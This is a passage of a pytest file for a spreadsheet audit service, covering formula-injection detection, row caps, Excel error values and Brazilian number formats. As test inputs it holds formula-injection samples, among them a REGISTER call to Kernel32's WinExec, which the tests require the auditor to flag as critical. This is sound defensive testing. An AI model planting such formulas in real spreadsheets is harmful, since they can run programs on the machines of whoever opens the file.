                [1, '=VLOOKUP("cmd",Rates!A:B,2,FALSE)'],
                [2, '=IF(A3="sh",1.5,2.5)'],
                [3, 4.5],
            ]
        }
    )
    content = with_cached_values(content, {"B2": "3.5", "B3": "2.5"})

    outcome = audit_xlsx(content)

    assert of_type(outcome, "FORMULA_INJECTION") == []
    rate = outcome.metadata_summary.columns[1]
    assert (rate.inferred_type, rate.non_null_count) == ("NUMERIC", 3)


@pytest.mark.parametrize(
    "formula", ['=IMAGE("x")', '=_xlfn.IMAGE(A1,"alt")', '=REGISTER("Kernel32","WinExec")']
)
def test_image_and_register_formulas_are_critical_even_with_a_cached_value(formula: str) -> None:
    content = xlsx_bytes({"Data": [["amount", "note"], [1, formula], [2, "ok"]]})
    content = with_cached_values(content, {"B2": "0"})

    [finding] = of_type(audit_xlsx(content), "FORMULA_INJECTION")

    assert (finding.row_index, finding.column_name, finding.severity) == (2, "note", "CRITICAL")
    assert finding.observed_value == "'" + formula


# (4) A physical row cap that also counts blank and styled filler rows.


def test_the_physical_row_caps_are_250_000_standard_and_62_500_demo() -> None:
    assert file_validator.MAX_PHYSICAL_ROWS_STANDARD == 250_000
    assert file_validator.MAX_PHYSICAL_ROWS_DEMO == 62_500


def physical_csv(data_rows: int, blank_rows: int) -> str:
    return "amount\n" + "".join(f"{i}\n" for i in range(1, data_rows + 1)) + "\n" * blank_rows


def audit_with_physical_cap(csv_text: str, cap: int) -> AuditOutcome:
    return audit_spreadsheet(
        csv_text.encode(), "CSV", max_rows=100_000, is_demo=False, max_physical_rows=cap
    )


def test_a_csv_at_the_physical_row_cap_is_audited() -> None:
    # 1 header + 3 data rows + 6 blank lines = 10 physical rows.
    outcome = audit_with_physical_cap(physical_csv(3, 6), cap=10)

    assert outcome.row_count == 3


def test_blank_csv_lines_past_the_physical_row_cap_fail_the_audit() -> None:
    with pytest.raises(
        SpreadsheetAuditError,
        match=r"^Spreadsheet exceeds the maximum allowed physical row limit of 10 rows "
        r"for standard accounts\.$",
    ):
        audit_with_physical_cap(physical_csv(3, 7), cap=10)


def test_leading_blank_lines_count_toward_the_physical_row_cap() -> None:
    with pytest.raises(SpreadsheetAuditError, match="physical row limit"):
        audit_with_physical_cap("\n" * 8 + "amount\n1\n2\n", cap=10)


@pytest.mark.parametrize(
    ("is_demo", "message"),
    [
        (True, "physical row limit of 62,500 rows for demo sessions."),
        (False, "physical row limit of 250,000 rows for standard accounts."),
    ],
)
def test_the_physical_row_cap_defaults_to_the_tier_cap(is_demo: bool, message: str) -> None:
    cap = 62_500 if is_demo else 250_000
    csv_text = physical_csv(2, cap - 2)  # cap + 1 physical rows

    with pytest.raises(SpreadsheetAuditError, match=re.escape(message)):
        audit_spreadsheet(csv_text.encode(), "CSV", max_rows=100_000, is_demo=is_demo)


def test_a_demo_csv_under_the_standard_cap_passes_for_a_standard_user() -> None:
    csv_text = physical_csv(2, 62_500)

    outcome = audit_spreadsheet(csv_text.encode(), "CSV", max_rows=100_000, is_demo=False)

    assert outcome.row_count == 2


def styled_filler_xlsx(last_row: int) -> bytes:
    """Two data rows, then one styled, value-less cell at `last_row` (gaps filled by openpyxl)."""
    workbook = Workbook()
    sheet = workbook.active
    sheet.append(["invoice", "amount"])
    sheet.append(["INV-1", 10])
    sheet.append(["INV-2", 20])
    sheet.cell(row=last_row, column=1).font = Font(bold=True)
    buffer = io.BytesIO()
    workbook.save(buffer)
    return buffer.getvalue()


def test_styled_xlsx_filler_rows_past_the_physical_row_cap_fail_the_audit() -> None:
    content = styled_filler_xlsx(62_501)
    started = time.perf_counter()

    with pytest.raises(SpreadsheetAuditError, match="physical row limit of 62,500 rows"):
        audit_spreadsheet(content, "XLSX", max_rows=25_000, is_demo=True)

    assert time.perf_counter() - started < 10


def test_styled_xlsx_filler_rows_within_the_physical_row_cap_are_audited() -> None:
    outcome = audit_spreadsheet(styled_filler_xlsx(62_500), "XLSX", max_rows=25_000, is_demo=True)

    assert outcome.row_count == 2


# --- Structured references and Excel error values (design 2026-12-24) --------------------------

STRUCTURED = "=ROUND(Ledger[[#This Row],[amount]]/1.1,2)"


def test_a_structured_column_is_audited_by_its_saved_results() -> None:
    content = xlsx_bytes({"Data": [["amount", "net"], [11, STRUCTURED], [22, STRUCTURED]]})
    content = with_cached_values(content, {"B2": "10", "B3": "20"})

    outcome = audit_xlsx(content)

    assert outcome.anomalies == []
    net = outcome.metadata_summary.columns[1]
    assert (net.inferred_type, net.mean) == ("NUMERIC", 15)


def test_a_structured_formula_without_a_saved_result_is_plain_text() -> None:
    outcome = audit_xlsx(xlsx_bytes({"Data": [["amount", "net"], [11, STRUCTURED], [22, 20]]}))

    assert outcome.anomalies == []
    assert outcome.metadata_summary.columns[1].inferred_type == "CATEGORICAL"


def test_a_table_of_another_workbook_is_critical_even_with_a_saved_result() -> None:
    formula = "=SUM([1]!Rates[rate])"
    content = xlsx_bytes({"Data": [["amount", "net"], [11, formula], [22, 20]]})

    [finding] = of_type(audit_xlsx(with_cached_values(content, {"B2": "10"})), "FORMULA_INJECTION")

    assert (finding.row_index, finding.severity) == (2, "CRITICAL")
    assert finding.observed_value == "'" + formula


def test_a_structured_formula_in_a_csv_is_critical() -> None:
    [finding] = of_type(audit("id,net\nA,=SUM(Table1[Amount])\nB,2\n"), "FORMULA_INJECTION")

    assert (finding.row_index, finding.severity) == (2, "CRITICAL")


ENGLISH_ERRORS = [
    "#NULL!",
    "#DIV/0!",
    "#VALUE!",
    "#REF!",
    "#NAME?",
    "#NUM!",
    "#N/A",
    "#SPILL!",
    "#CALC!",
]
PORTUGUESE_ERRORS = ["#N/D", "#VALOR!", "#NOME?", "#NÚM!", "#NULO!", "#DESPEJAR!"]


@pytest.mark.parametrize("error", ENGLISH_ERRORS + PORTUGUESE_ERRORS)
def test_an_excel_error_is_a_missing_value_that_shows_the_error(error: str) -> None:
    outcome = audit(f"id,amount\nA,10\nB, {error} \nC,30\n")

    amount = outcome.metadata_summary.columns[1]
    assert (amount.inferred_type, amount.missing_count, amount.mean) == ("NUMERIC", 1, 20)
    [missing] = outcome.anomalies
    assert (missing.anomaly_type, missing.severity) == ("MISSING_VALUE", "LOW")
    assert (missing.row_index, missing.column_name) == (3, "amount")
    assert (missing.observed_value, missing.expected_or_threshold) == (error, "A value")


def test_an_accented_error_counts_in_a_csv_with_the_windows_encoding() -> None:
    content = "id,amount\nA,10\nB,#NÚM!\nC,30\n".encode("cp1252")

    outcome = audit_spreadsheet(content, "CSV", max_rows=100, is_demo=False)

    [missing] = outcome.anomalies
    assert (missing.anomaly_type, missing.observed_value) == ("MISSING_VALUE", "#NÚM!")


@pytest.mark.parametrize("cell", ["", "  ", "N/A", "NULL", "nan"])
def test_a_missing_value_without_an_error_reads_blank(cell: str) -> None:
    [missing] = audit(f"id,amount\nA,10\nB,{cell}\nC,30\n").anomalies

    assert missing.observed_value == "(blank)"


@pytest.mark.parametrize("text", ["see #REF!", "#REF! in B2", "#ref!", "#DIV/0", "#1042"])
def test_text_that_only_looks_like_an_error_stays_a_value(text: str) -> None:
    outcome = audit(f"id,note\nA,paid\nB,{text}\n")

    assert outcome.anomalies == []


def with_error_results(content: bytes, errors: dict[str, str]) -> bytes:
    """Store an error as the result of formula cells, as Excel does: `t="e"` and its name."""
    source = zipfile.ZipFile(io.BytesIO(content))
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as target:
        for item in source.infolist():
            data = source.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                for ref, error in errors.items():
                    data, replaced = re.subn(
                        rf'<c r="{ref}"([^>]*)>(\s*<f[^>]*>[^<]*</f>\s*)<v\s*/>'.encode(),
                        rf'<c r="{ref}" t="e"\1>\2<v>{error}</v>'.encode(),
                        data,
                    )
                    assert replaced == 1, ref
            target.writestr(item, data)
    return buffer.getvalue()


@pytest.mark.parametrize("formula", ["=A3/0", "=Ledger[[#This Row],[amount]]/0"])
def test_a_formula_that_saved_an_error_is_a_missing_value(formula: str) -> None:
    content = xlsx_bytes({"Data": [["amount", "rate"], [1, 0.5], [2, formula], [3, 1.5]]})

    outcome = audit_xlsx(with_error_results(content, {"B3": "#DIV/0!"}))

    rate = outcome.metadata_summary.columns[1]
    assert (rate.inferred_type, rate.missing_count, rate.mean) == ("NUMERIC", 1, 1)
    [missing] = outcome.anomalies
    assert (missing.row_index, missing.observed_value) == (3, "#DIV/0!")


def test_one_error_does_not_hide_the_outliers_of_the_amount_column() -> None:
    # Measured on 2026-12-24: a single #DIV/0! dropped both planted payments and Benford's Law.
    workbook = load_workbook(io.BytesIO(build_payables_ledger()))
    workbook.worksheets[0]["F12"] = "#DIV/0!"
    buffer = io.BytesIO()
    workbook.save(buffer)

    outcome = audit_xlsx(buffer.getvalue())

    assert [f.observed_value for f in of_type(outcome, "OUTLIER_IQR")] == ["187500", "96400"]
    assert len(of_type(outcome, "BENFORD_VIOLATION")) == 1


def test_a_column_of_errors_is_empty_and_reported_once() -> None:
    outcome = audit("id,rate\nA,#REF!\nB,#REF!\n")

    assert outcome.metadata_summary.columns[1].inferred_type == "EMPTY"
    [finding] = outcome.anomalies
    assert (finding.row_index, finding.observed_value) == (None, "0 of 2 rows have a value")


def test_an_error_in_a_key_column_makes_no_partial_duplicate() -> None:
    outcome = audit("invoice_id,amount\n#REF!,10\n#REF!,20\nI3,30\n", key_columns=["invoice_id"])

    assert of_type(outcome, "DUPLICATE_PARTIAL") == []


# --- Brazilian ledgers: the number format of a column ------------------------------------------


def brazilian_csv(headers: Sequence[str], rows: Sequence[Sequence[str]]) -> bytes:
    """A CSV as spreadsheet software in Portuguese saves it: `;` between the columns."""
    out = io.StringIO()
    writer = csv.writer(out, delimiter=";")
    writer.writerow(headers)
    writer.writerows(rows)
    return out.getvalue().encode()


def audit_bytes(content: bytes, *, key_columns: list[str] | None = None) -> AuditOutcome:
    return audit_spreadsheet(
        content, "CSV", max_rows=100_000, is_demo=False, key_columns=key_columns
    )


def amounts_of(
    cells: Sequence[str], **others: Sequence[str]
) -> tuple[str, float | None, float | None]:
    """The type, minimum and maximum of a column with these cells, beside the `others`."""
    columns = {"item": [f"item {n}" for n in range(len(cells))], "x": cells, **others}
    outcome = audit_bytes(brazilian_csv(list(columns), list(zip(*columns.values(), strict=True))))
    profile = outcome.metadata_summary.columns[1]
    return profile.inferred_type, profile.min_value, profile.max_value


@pytest.mark.parametrize(
    ("cells", "low", "high"),
    [
        (["1.245,80", "99,90"], 99.9, 1245.8),
        (["1.234.567", "500"], 500.0, 1_234_567.0),
        (["0,123", "0,500"], 0.123, 0.5),
        (["R$ 1.245,80", "-R$ 3,00"], -3.0, 1245.8),
        (["R$\u00a01.245,80", "R$ -1.245,80"], -1245.8, 1245.8),
        (["(1.245,80)", "R$ -"], -1245.8, 0.0),
        (["(R$ 1.245,80)", "-"], -1245.8, 0.0),
        (["12,5%", "3%"], 0.03, 0.125),
        (["1,5e3", "2,25"], 2.25, 1500.0),
        (["1,234.56", "12.5"], 12.5, 1234.56),
        (["$-1,200.00", "$ 7.50"], -1200.0, 7.5),
        (["0.123", "0.500"], 0.123, 0.5),
        (["850", "12"], 12.0, 850.0),
    ],
)
def test_a_number_is_read_in_the_format_of_its_column(
    cells: list[str], low: float, high: float
) -> None:
    inferred, lowest, highest = amounts_of(cells)

    assert inferred == "NUMERIC"
    assert lowest == pytest.approx(low)
    assert highest == pytest.approx(high)


@pytest.mark.parametrize(
    "cells",
    [
        ["1.245,80", "1,245.80"],
        ["10.0.0.1"],
        ["31.12.2026"],
        ["123.456.789-01"],
        ["1.2.3"],
        ["1.23,4"],
        ["1234.567,8"],
        ["-R$-1"],
        ["(R$ -1,00)"],
        ["R$"],
    ],
)
def test_text_that_only_looks_like_a_number_stays_text(cells: list[str]) -> None:
    assert amounts_of(cells)[0] == "CATEGORICAL"


@pytest.mark.parametrize(
    ("others", "value"),
    [
        ({}, 1.5),
        ({"y": ["10,50"]}, 1500.0),
        ({"y": ["10.50"]}, 1.5),
        ({"y": ["10,50"], "z": ["10.50"]}, 1.5),
        ({"y": ["2.000"], "z": ["850"]}, 1.5),
        ({"y": ["10,50"], "z": ["1.2.3"]}, 1500.0),
    ],
)
def test_the_rest_of_the_file_settles_an_ambiguous_column(
    others: dict[str, list[str]], value: float
) -> None:
    assert amounts_of(["1.500"], **others) == ("NUMERIC", value, value)


def test_a_comma_that_may_be_either_is_a_decimal_comma_beside_one() -> None:
    assert amounts_of(["1,234"])[1] == 1234.0
    assert amounts_of(["1,234"], y=["10,5"])[1] == pytest.approx(1.234)


def test_text_cells_of_a_workbook_are_read_in_the_format_of_their_column() -> None:
    outcome = audit_xlsx(
        xlsx_bytes({"Razão": [["x", "y"], ["1.500", "10,50"], [2000, "1.245,80"], [None, 3.5]]})
    )

    quantity, amount = outcome.metadata_summary.columns
    assert (quantity.inferred_type, quantity.min_value, quantity.max_value) == (
        "NUMERIC",
        1500.0,
        2000.0,
    )
    assert amount.min_value == 3.5
    assert amount.max_value == pytest.approx(1245.8)


def brazilian_amount(text: str) -> str:
    """`-1245.80` as `-1.245,80`; other text as it is."""
    try:
        value = float(text)
    except ValueError:
        return text
    return f"{value:,.2f}".translate(str.maketrans(",.", ".,"))


def sample_ledger_in_brazilian_format(headers: dict[str, str] | None = None) -> bytes:
    with SAMPLE_LEDGER.open(encoding="utf-8", newline="") as source:
        names, *rows = csv.reader(source)
    amount = names.index("amount")
    return brazilian_csv(
        [(headers or {}).get(name, name) for name in names],
        [[*row[:amount], brazilian_amount(row[amount]), *row[amount + 1 :]] for row in rows],
    )


def test_a_ledger_gives_the_same_findings_in_both_number_formats() -> None:
    original = audit_bytes(SAMPLE_LEDGER.read_bytes())
    brazilian = audit_bytes(sample_ledger_in_brazilian_format())

    assert original.total_anomalies == 12
    assert [(f.anomaly_type, f.severity, f.row_index, f.details) for f in brazilian.anomalies] == [
        (f.anomaly_type, f.severity, f.row_index, f.details) for f in original.anomalies
    ]
    # The finding shows the cell as the file has it.
    assert {f.observed_value for f in of_type(brazilian, "OUTLIER_IQR")} == {
        brazilian_amount(f.observed_value) for f in of_type(original, "OUTLIER_IQR")
    }


def test_a_negative_brazilian_amount_is_a_number_and_not_a_finding() -> None:
    outcome = audit_bytes(brazilian_csv(["item", "x"], [["a", "-1.245,80"], ["b", "10,00"]]))

    assert outcome.metadata_summary.columns[1].min_value == pytest.approx(-1245.8)
    assert outcome.total_anomalies == 0


@pytest.mark.parametrize(
    "cell",
    ["-" + " " * 100_000 + "x", "R$" + " " * 100_000 + "x", "1" * 100_000 + "x"],
    ids=["sign", "symbol", "digits"],
)
def test_a_hostile_cell_is_read_in_linear_time(cell: str) -> None:
    started = time.perf_counter()

    assert amounts_of([cell])[0] == "CATEGORICAL"

    assert time.perf_counter() - started < 2


# --- Brazilian ledgers: Portuguese headers -----------------------------------------------------

PORTUGUESE_HEADERS = {
    "invoice_id": "nota_fiscal",
    "vendor_code": "código_fornecedor",
    "vendor_name": "fornecedor",
    "invoice_date": "data_emissão",
    "cost_center": "centro_custo",
    "amount": "valor",
    "description": "descrição",
}


def exposure_of(outcome: AuditOutcome) -> executive_report_service.FinancialExposure:
    return executive_report_service.compute_financial_exposure(
        outcome.metadata_summary,
        [
            executive_report_service.ReportFinding(**dataclasses.asdict(finding))
            for finding in outcome.anomalies
        ],
    )


def test_a_ledger_with_portuguese_headers_gives_the_same_findings() -> None:
    original = audit_bytes(SAMPLE_LEDGER.read_bytes())
    brazilian = audit_bytes(sample_ledger_in_brazilian_format(PORTUGUESE_HEADERS))

    assert brazilian.metadata_summary.key_columns_used == ["nota_fiscal", "código_fornecedor"]
    assert [(f.anomaly_type, f.row_index) for f in brazilian.anomalies] == [
        (f.anomaly_type, f.row_index) for f in original.anomalies
    ]
    exposure = exposure_of(brazilian)
    assert (exposure.amount, exposure.currency, exposure.column) == (284_250.0, "BRL", "valor")
    assert exposure_of(original).currency == "USD"


@pytest.mark.parametrize(
    "header",
    [
        "valor",
        "Valor (R$)",
        "preço_unitário",
        "Débito",
        "Crédito",
        "saldo",
        "saldo_conta",
        "valor_nota",
        "Valor Líquido",
        "account_balance",
    ],
)
def test_a_portuguese_money_column_is_benford_tested_and_carries_the_exposure(header: str) -> None:
    outcome = audit_bytes(column_csv(header, benford_values(BENFORD_HIGH)).encode())

    [analysis] = outcome.metadata_summary.benford_analyses
    assert analysis.status == "VIOLATION"
    assert exposure_of(outcome).column == header


@pytest.mark.parametrize(
    "header",
    [
        "centro_custo",
        "data_pagamento",
        "quantidade",
        "número NF",
        "taxa_juros",
        "percentual_desconto",
        "Alíquota do imposto",
    ],
)
def test_a_portuguese_measure_that_is_not_money_carries_no_exposure(header: str) -> None:
    outcome = audit_bytes(column_csv(header, [10, 20, 30, 40]).encode())

    assert outcome.metadata_summary.columns[0].inferred_type == "NUMERIC"
    assert exposure_of(outcome).column is None


@pytest.mark.parametrize(
    "header",
    [
        "conta",
        "Número da conta",
        "CNPJ",
        "cpf",
        "código",
        "matrícula",
        "documento",
        "nota",
        "ano",
        "mês",
    ],
)
def test_portuguese_identifiers_and_dates_are_not_benford_eligible(header: str) -> None:
    outcome = audit(column_csv(header, benford_values(BENFORD_HIGH)))

    assert_benford_suppressed(outcome, 100)


@pytest.mark.parametrize(
    ("headers", "keys"),
    [
        (["número NF", "CNPJ"], ["número NF", "CNPJ"]),
        (["Documento", "código_fornecedor"], ["Documento", "código_fornecedor"]),
        (["Txn Ref", "conta"], ["Txn Ref", "conta"]),
        (["invoice_id", "account_no"], ["invoice_id", "account_no"]),
        (["fatura", "fornecedor"], ["fatura"]),
        (["conta", "histórico"], []),
        (["número da conta", "histórico"], []),
        (["CNPJ", "matrícula"], []),
        (["account", "description"], []),
        (["account_id", "name"], []),
        (["data_documento", "histórico"], []),
        (["vencimento", "emissão_nota"], []),
    ],
)
def test_a_party_column_is_a_key_only_beside_another_key(
    headers: list[str], keys: list[str]
) -> None:
    rows = [["A1", "x", "1"], ["A1", "x", "2"], ["A2", "y", "3"]]

    outcome = audit_bytes(brazilian_csv([*headers, "valor"], rows))

    assert outcome.metadata_summary.key_columns_used == keys
    assert len(of_type(outcome, "DUPLICATE_PARTIAL")) == (1 if keys else 0)


def test_the_caller_may_name_a_party_column_as_the_key() -> None:
    content = brazilian_csv(["conta", "valor"], [["1.1", "1,00"], ["1.1", "2,00"]])

    outcome = audit_bytes(content, key_columns=["conta"])

    assert outcome.metadata_summary.key_columns_used == ["conta"]
    assert len(of_type(outcome, "DUPLICATE_PARTIAL")) == 1


@pytest.mark.parametrize(
    ("header", "currency"),
    [
        ("valor", "BRL"),
        ("Preço", "BRL"),
        ("valor (R$)", "BRL"),
        ("valor_eur", "EUR"),
        ("valor (US$)", "USD"),
        ("valor ($)", "USD"),
        ("valor_usd", "USD"),
        ("total", "USD"),
        ("amount (R$)", "BRL"),
        ("amount ($)", "USD"),
    ],
)
def test_a_portuguese_money_column_is_in_reais_unless_its_header_says_otherwise(
    header: str, currency: str
) -> None:
    [profile] = audit_bytes(column_csv(header, [1, 2]).encode()).metadata_summary.columns

    assert executive_report_service.infer_currency(profile) == currency
